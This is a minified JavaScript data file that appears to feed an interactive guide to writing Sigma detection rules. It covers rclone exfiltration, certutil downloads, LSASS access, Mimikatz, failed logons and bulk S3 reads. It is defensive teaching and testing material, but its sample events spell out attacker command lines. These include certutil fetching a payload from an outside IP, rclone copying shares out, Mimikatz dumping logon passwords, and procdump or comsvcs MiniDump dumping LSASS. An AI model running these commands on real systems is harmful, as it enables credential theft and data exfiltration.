var e={"detection-as-code/rule-packs":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`forking-an-upstream-rule`,text:`Forking an upstream rule`},title:`Rclone execution, including renamed binaries`,rule:`title: Rclone execution, including renamed binaries
id: 4c1e8a52-7d3b-4f60-9a2e-5b8c0d1f6e73
related:
  - id: e37db05d-d1f9-49c8-b464-cee1a4b11638 # PUA - Rclone Execution (SigmaHQ)
    type: derived
status: experimental
description: Detects rclone, including renamed copies, by its command-line structure
author: Contoso detection team
date: 2026-12-18
tags:
  - attack.exfiltration
  - attack.t1567.002
logsource:
  product: windows
  category: process_creation
detection:
  selection_specific_options:
    CommandLine|contains|all:
      - '--config '
      - '--no-check-certificate '
      - ' copy '
  selection_rclone_img:
    - Image|endswith: '\\rclone.exe'
    - Description: 'Rsync for cloud storage'
  selection_rclone_cli:
    CommandLine|contains:
      - 'copy'
      - 'sync'
      - 'config'
      - 'remote'
      - 'mega'
  selection_renamed_verb:
    CommandLine|contains:
      - ' copy '
      - ' sync '
  selection_renamed_flags:
    CommandLine|contains:
      - '--transfers'
      - '--multi-thread-streams'
      - '--ignore-existing'
  condition: selection_specific_options or all of selection_rclone_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs rclone to copy the Finance share to MEGA", "Image": "C:\\\\Users\\\\Public\\\\rclone.exe", "CommandLine": "rclone.exe copy C:\\\\Shares\\\\Finance mega:finance --transfers 8"},
  {"_expect": true, "_note": "An attacker runs rclone renamed as svcupd.exe to copy Finance files out", "Image": "C:\\\\ProgramData\\\\svcupd.exe", "CommandLine": "svcupd.exe copy \\\\\\\\FS01\\\\Finance remote:loot --config C:\\\\ProgramData\\\\rc.conf --transfers 16 --ignore-existing"},
  {"_expect": false, "_note": "A user mirrors a data folder to a backup drive with robocopy", "Image": "C:\\\\Windows\\\\System32\\\\Robocopy.exe", "CommandLine": "robocopy C:\\\\Data D:\\\\Backup /MIR /MT:16"},
  {"_expect": false, "_note": "A developer sets a global line-ending option in git", "Image": "C:\\\\Program Files\\\\Git\\\\cmd\\\\git.exe", "CommandLine": "git.exe config --global core.autocrlf true"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-fixed-fork`,text:`The fixed fork`},title:`Rclone execution, including renamed binaries`,rule:`title: Rclone execution, including renamed binaries
id: 4c1e8a52-7d3b-4f60-9a2e-5b8c0d1f6e73
related:
  - id: e37db05d-d1f9-49c8-b464-cee1a4b11638 # PUA - Rclone Execution (SigmaHQ)
    type: derived
status: experimental
description: Detects rclone, including renamed copies, by its command-line structure
author: Contoso detection team
date: 2026-12-18
tags:
  - attack.exfiltration
  - attack.t1567.002
logsource:
  product: windows
  category: process_creation
detection:
  selection_specific_options:
    CommandLine|contains|all:
      - '--config '
      - '--no-check-certificate '
      - ' copy '
  selection_rclone_img:
    - Image|endswith: '\\rclone.exe'
    - Description: 'Rsync for cloud storage'
  selection_rclone_cli:
    CommandLine|contains:
      - 'copy'
      - 'sync'
      - 'config'
      - 'remote'
      - 'mega'
  selection_renamed_verb:
    CommandLine|contains:
      - ' copy '
      - ' sync '
  selection_renamed_flags:
    CommandLine|contains:
      - '--transfers'
      - '--multi-thread-streams'
      - '--ignore-existing'
  condition: selection_specific_options or all of selection_rclone_* or all of selection_renamed_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs rclone to copy the Finance share to MEGA", "Image": "C:\\\\Users\\\\Public\\\\rclone.exe", "CommandLine": "rclone.exe copy C:\\\\Shares\\\\Finance mega:finance --transfers 8"},
  {"_expect": true, "_note": "An attacker runs rclone renamed as svcupd.exe to copy Finance files out", "Image": "C:\\\\ProgramData\\\\svcupd.exe", "CommandLine": "svcupd.exe copy \\\\\\\\FS01\\\\Finance remote:loot --config C:\\\\ProgramData\\\\rc.conf --transfers 16 --ignore-existing"},
  {"_expect": false, "_note": "A user mirrors a data folder to a backup drive with robocopy", "Image": "C:\\\\Windows\\\\System32\\\\Robocopy.exe", "CommandLine": "robocopy C:\\\\Data D:\\\\Backup /MIR /MT:16"},
  {"_expect": false, "_note": "A developer sets a global line-ending option in git", "Image": "C:\\\\Program Files\\\\Git\\\\cmd\\\\git.exe", "CommandLine": "git.exe config --global core.autocrlf true"}
]
`}],health:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`a-canary-on-a-managed-platform`,text:`A canary on a managed platform`},title:`Detection canary command`,rule:`title: Detection canary command
status: test
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\cmd.exe'
    CommandLine|contains: 'dstudio-canary-'
  condition: selection
level: informational
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`,`log_scale@crowdstrike_falcon`,`splunk`],events:`[
  {"_expect": true, "_note": "The 09:00 scheduled canary on the test host", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c echo dstudio-canary-daily", "Computer": "CANARY-WIN01.contoso.com"},
  {"_expect": false, "_note": "An ordinary echo from a build script", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c echo build finished", "Computer": "BUILD07.contoso.com"}
]
`}],elastic:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`data-streams`,text:`Data streams`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[{yaml:`name: Process data streams
priority: 100
allowed_backends:
  - esql
postprocessing:
  - id: process_streams
    type: replace
    pattern: '^from \\* metadata'
    replacement: 'from logs-windows.sysmon_operational-*, logs-endpoint.events.process-* metadata'
    rule_conditions:
      - type: logsource
        category: process_creation
`}],filters:[],targets:[`esql@ecs_windows`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`three-query-languages`,text:`Three query languages`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
`,pipelines:[],filters:[],targets:[`esql@ecs_windows`,`eql@ecs_windows`,`lucene@ecs_windows`,`esql@ecs_windows+ecs_windows_elastic_defend`],events:`[
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in lowercase", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in uppercase", "Image": "C:\\\\WINDOWS\\\\SYSTEM32\\\\CERTUTIL.EXE", "CommandLine": "CERTUTIL -URLCACHE -F http://203.0.113.5/a.exe a.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`counting-failed-logons`,text:`Counting failed logons`},title:`Failed remote logon`,rule:`title: Failed remote logon
id: 5b7c2d91-3e4f-4a6b-8c9d-0e1f2a3b4c5d
name: failed_remote_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType:
      - 3
      - 10
  condition: selection
---
title: Many failed logons from one source
correlation:
  type: event_count
  rules:
    - failed_remote_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    gte: 20
level: medium
`,pipelines:[],filters:[],targets:[`lucene@ecs_windows`,`esql@ecs_windows`,`eql@ecs_windows`],events:`[
  {"_expect": true, "_note": "A remote client fails a network logon as alice", "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"},
  {"_expect": true, "_note": "A remote client fails an RDP logon as bob", "EventID": 4625, "LogonType": 10, "TargetUserName": "bob", "IpAddress": "198.51.100.7"},
  {"_expect": false, "_note": "The backup service account fails a service logon", "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"},
  {"_expect": false, "_note": "Carol mistypes her password at the local console", "EventID": 4625, "LogonType": 2, "TargetUserName": "carol", "IpAddress": "127.0.0.1"}
]
`,replay:`[
  {"note": "One address fails twenty network logons in five minutes", "alert": true, "every": "15s", "events": [
    {"_times": 20, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "A service retries a stale password forty times", "alert": false, "every": "10s", "events": [
    {"_times": 40, "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"}
  ]}
]
`}],sentinelone:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`reading-the-converted-query`,text:`Reading the converted query`},title:`Rundll32 without arguments`,rule:`title: Rundll32 without arguments
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    CommandLine|endswith:
      - '\\rundll32.exe'
      - '\\rundll32.exe"'
      - '\\rundll32'
  filter_main_kiosk:
    ParentImage: 'C:\\Program Files\\Contoso Kiosk\\shell.exe'
  condition: selection and not filter_main_kiosk
level: high
`,pipelines:[],filters:[],targets:[`sentinel_one_pq`,`sentinel_one`],events:`[
  {"_expect": true, "_note": "Rundll32 as a sacrificial process", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\update.exe"},
  {"_expect": true, "_note": "The same with a quoted path", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\rundll32.exe\\"", "ParentImage": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\update.exe"},
  {"_expect": false, "_note": "Opening a Control Panel item", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe shell32.dll,Control_RunDLL desk.cpl", "ParentImage": "C:\\\\Windows\\\\explorer.exe"},
  {"_expect": false, "_note": "The kiosk shell, which starts it bare", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso Kiosk\\\\shell.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`deploying-as-custom-detection-rules`,text:`Deploying as custom detection rules`},title:`Whoami all`,rule:`title: Whoami all
id: c248c896-e412-4279-8c15-1c558067b6fa
description: Detects whoami.exe enumerating the current token, groups and privileges.
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\whoami.exe'
    CommandLine|contains|windash: ' -all'
  condition: selection
level: medium
`,pipelines:[{yaml:`name: SentinelOne custom detection rule
priority: 100
allowed_backends: [sentinel_one_pq]
postprocessing:
  - id: custom_detection_body
    type: template
    template: |-
      {
        "data": {
          "name": {{ rule.title | tojson }},
          "description": {{ ((rule.description or "") ~ " Sigma: " ~ rule.id) | tojson }},
          "queryType": "events",
          "queryLang": "2.0",
          "severity": "{{ rule.level.name | capitalize if rule.level and rule.level.name != 'INFORMATIONAL' else 'Low' }}",
          "status": "Disabled",
          "expirationMode": "Permanent",
          "treatAsThreat": "UNDEFINED",
          "networkQuarantine": false,
          "s1ql": {{ query | tojson }}
        },
        "filter": {"siteIds": ["<siteId>"]}
      }
`,target:`sentinel_one_pq`}],filters:[],targets:[`sentinel_one_pq`]}],thresholds:[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`volume-and-the-group-field`,text:`Volume and the group field`},title:`S3 object read`,rule:`title: S3 object read
id: 5d0a7c3e-91b4-4f62-a8d7-3e6b20c1f945
name: s3_object_read
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: s3.amazonaws.com
    eventName: GetObject
  condition: selection
level: informational
---
title: Bulk download from S3
id: b7e2f810-4c6d-4a35-9f08-d1a5c3728e64
correlation:
  type: event_count
  rules: [s3_object_read]
  group-by: [userIdentity.arn]
  timespan: 1h
  condition:
    gte: 500
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],replay:`[
  {"note": "The config sync reads 600 small files", "alert": false, "every": "5s", "events": [
    {"_times": 600, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/config-sync/nightly", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/config-sync"}}}, "requestParameters": {"bucketName": "contoso-config", "key": "app-{n}.json"}, "additionalEventData": {"bytesTransferredOut": 40960}}
  ]},
  {"note": "A stolen role copies twelve 1 GB database dumps", "alert": true, "every": "4m", "events": [
    {"_times": 12, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/i-0abc12345", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "dump-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}}
  ]},
  {"note": "The same theft, with a new session name every three files", "alert": true, "every": "4m", "events": [
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-1", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part1-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}},
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-2", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part2-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}},
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-3", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part3-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}},
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-4", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part4-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`volume-and-the-group-field`,text:`Volume and the group field`},title:`S3 object read`,rule:`title: S3 object read
id: 5d0a7c3e-91b4-4f62-a8d7-3e6b20c1f945
name: s3_object_read
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: s3.amazonaws.com
    eventName: GetObject
  condition: selection
level: informational
---
title: Bulk download from S3
id: b7e2f810-4c6d-4a35-9f08-d1a5c3728e64
correlation:
  type: value_sum
  rules: [s3_object_read]
  group-by: [userIdentity.sessionContext.sessionIssuer.arn]
  timespan: 1h
  condition:
    field: additionalEventData.bytesTransferredOut
    gte: 5368709120
level: high
`,pipelines:[],filters:[],targets:[`loki`,`sqlite`],replay:`[
  {"note": "The config sync reads 600 small files", "alert": false, "every": "5s", "events": [
    {"_times": 600, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/config-sync/nightly", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/config-sync"}}}, "requestParameters": {"bucketName": "contoso-config", "key": "app-{n}.json"}, "additionalEventData": {"bytesTransferredOut": 40960}}
  ]},
  {"note": "A stolen role copies twelve 1 GB database dumps", "alert": true, "every": "4m", "events": [
    {"_times": 12, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/i-0abc12345", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "dump-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}}
  ]},
  {"note": "The same theft, with a new session name every three files", "alert": true, "every": "4m", "events": [
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-1", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part1-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}},
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-2", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part2-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}},
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-3", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part3-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}},
    {"_times": 3, "eventSource": "s3.amazonaws.com", "eventName": "GetObject", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/orders-api/session-4", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/orders-api"}}}, "requestParameters": {"bucketName": "contoso-backups", "key": "part4-{n}.sql.gz"}, "additionalEventData": {"bytesTransferredOut": 1073741824}}
  ]}
]
`}],"field-availability":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`exclusions-on-a-missing-field`,text:`Exclusions on a missing field`},title:`Rundll32 loads a DLL from the Public folder`,rule:`title: Rundll32 loads a DLL from the Public folder
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\rundll32.exe'
    CommandLine|contains: '\\Users\\Public\\'
  filter_main_agent:
    ParentImage: 'C:\\Program Files\\Contoso\\Agent\\agent.exe'
  condition: selection and not 1 of filter_main_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A loader started from cmd runs a DLL dropped in Public", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\x.dll,Start"},
  {"_expect": false, "_note": "The Contoso agent loads its plug-in from Public, which is approved", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Agent\\\\agent.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\Contoso\\\\plugin.dll,Run"},
  {"_expect": true, "_note": "The same loader on a 2012 R2 server, whose 4688 event has no parent name", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\x.dll,Start"},
  {"_expect": false, "_note": "Explorer opens display settings through a System32 DLL", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`testing-bits-in-a-mask`,text:`Testing bits in a mask`},title:`LSASS memory read access`,rule:`title: LSASS memory read access
logsource:
  product: windows
  category: process_access
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess|re|i: '^0x[0-9a-f]*[13579bdf][0-9a-f]$'
  filter_main_edr:
    SourceImage: 'C:\\Program Files\\Contoso\\EDR\\contoso-sensor.exe'
  condition: selection and not 1 of filter_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Mimikatz renamed as wuauhelper.exe opens LSASS with the rights to read memory", "SourceImage": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": true, "_note": "An unknown health.exe in ProgramData opens LSASS with full access", "SourceImage": "C:\\\\ProgramData\\\\svc\\\\health.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1fffff"},
  {"_expect": true, "_note": "An unknown dbg.exe in Public opens LSASS to read memory plus extra rights", "SourceImage": "C:\\\\Users\\\\Public\\\\dbg.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1418"},
  {"_expect": false, "_note": "The Contoso EDR sensor opens LSASS with full access, which is expected", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\EDR\\\\contoso-sensor.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1fffff"},
  {"_expect": false, "_note": "The inventory agent opens LSASS only to query basic process details", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\inventory-agent.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1000"},
  {"_expect": false, "_note": "The backup agent opens LSASS to query and synchronize, without reading memory", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\backup-agent.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x101400"}
]
`}],behaviour:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-hash`,text:`Matching the hash`},title:`Known Mimikatz build by hash`,rule:`title: Known Mimikatz build by hash
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Hashes|contains: 'SHA256=6F3A9C1E0B7D24F58A61C3E9D0B2F47A8E5C1D9B3A7F60E2C4D8B1A5F9E3C702'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs Mimikatz from the Downloads folder to dump logon passwords", "Image": "C:\\\\Users\\\\jsmith\\\\Downloads\\\\mimikatz.exe", "OriginalFileName": "mimikatz.exe", "CommandLine": "mimikatz.exe \\"privilege::debug\\" \\"sekurlsa::logonpasswords\\" exit", "Hashes": "MD5=0C3B7E5A9F1D2E4B6A8C0D1E2F3A4B5C,SHA256=6F3A9C1E0B7D24F58A61C3E9D0B2F47A8E5C1D9B3A7F60E2C4D8B1A5F9E3C702"},
  {"_expect": true, "_note": "An attacker renames the same Mimikatz build to wuauhelper.exe in Public", "Image": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "OriginalFileName": "mimikatz.exe", "CommandLine": "wuauhelper.exe \\"privilege::debug\\" \\"sekurlsa::logonpasswords\\" exit", "Hashes": "MD5=0C3B7E5A9F1D2E4B6A8C0D1E2F3A4B5C,SHA256=6F3A9C1E0B7D24F58A61C3E9D0B2F47A8E5C1D9B3A7F60E2C4D8B1A5F9E3C702"},
  {"_expect": false, "_note": "An attacker runs a recompiled Mimikatz with new hashes under a renamed file", "Image": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "OriginalFileName": "mimikatz.exe", "CommandLine": "wuauhelper.exe \\"privilege::debug\\" \\"sekurlsa::logonpasswords\\" exit", "Hashes": "MD5=9A1F4C7E2B8D3A6F0E5C1B9D7A2E4F68,SHA256=D41E8B7A2C9F05E6B3A1D8C4F7E2093B5A6C1D8E4F7B2A9C0E3D6F1B8A5C4E27"},
  {"_expect": false, "_note": "A user checks their own privileges with whoami", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami /priv", "Hashes": "MD5=7B2E4D6F8A0C1E3B5D7F9A1C3E5B7D90,SHA256=1C4E7A0D3F6B9E2C5A8D1F4B7E0A3C6F9B2E5D8A1C4F7B0E3D6A9C2F5B8E1D47"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-tool`,text:`Matching the tool`},title:`Mimikatz by original file name or arguments`,rule:`title: Mimikatz by original file name or arguments
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    OriginalFileName: 'mimikatz.exe'
  selection_cli:
    CommandLine|contains: 'sekurlsa::'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A recompiled Mimikatz renamed to wuauhelper.exe keeps its original file name", "Image": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "OriginalFileName": "mimikatz.exe", "CommandLine": "wuauhelper.exe \\"privilege::debug\\" \\"sekurlsa::logonpasswords\\" exit"},
  {"_expect": false, "_note": "ProcDump writes a full LSASS dump, and the Mimikatz rule misses it", "Image": "C:\\\\Users\\\\Public\\\\procdump64.exe", "OriginalFileName": "procdump", "CommandLine": "procdump64.exe -accepteula -ma lsass.exe C:\\\\Windows\\\\Temp\\\\l.dmp"},
  {"_expect": false, "_note": "rundll32 dumps LSASS through comsvcs.dll MiniDump, and the Mimikatz rule misses it", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll, MiniDump 624 C:\\\\Windows\\\\Temp\\\\l.dmp full"},
  {"_expect": false, "_note": "Task Manager creates a dump file of LSASS, and the Mimikatz rule misses it", "Image": "C:\\\\Windows\\\\System32\\\\Taskmgr.exe", "OriginalFileName": "Taskmgr.exe", "CommandLine": "\\"C:\\\\Windows\\\\system32\\\\taskmgr.exe\\" /4"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-behaviour`,text:`Matching the behaviour`},title:`LSASS memory read access`,rule:`title: LSASS memory read access
logsource:
  product: windows
  category: process_access
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess:
      - '0x1010'
      - '0x1410'
      - '0x1438'
      - '0x143a'
  filter_main_edr:
    SourceImage: 'C:\\Program Files\\Contoso\\EDR\\contoso-sensor.exe'
  condition: selection and not 1 of filter_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Mimikatz renamed as wuauhelper.exe opens LSASS with the rights to read memory", "SourceImage": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": true, "_note": "An unknown health.exe in ProgramData opens LSASS with full access", "SourceImage": "C:\\\\ProgramData\\\\svc\\\\health.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1fffff"},
  {"_expect": true, "_note": "An unknown dbg.exe in Public opens LSASS to read memory plus extra rights", "SourceImage": "C:\\\\Users\\\\Public\\\\dbg.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1418"},
  {"_expect": false, "_note": "The Contoso EDR sensor opens LSASS with full access, which is expected", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\EDR\\\\contoso-sensor.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1fffff"},
  {"_expect": false, "_note": "The inventory agent opens LSASS only to query basic process details", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\inventory-agent.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1000"},
  {"_expect": false, "_note": "The backup agent opens LSASS to query and synchronize, without reading memory", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\backup-agent.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x101400"}
]
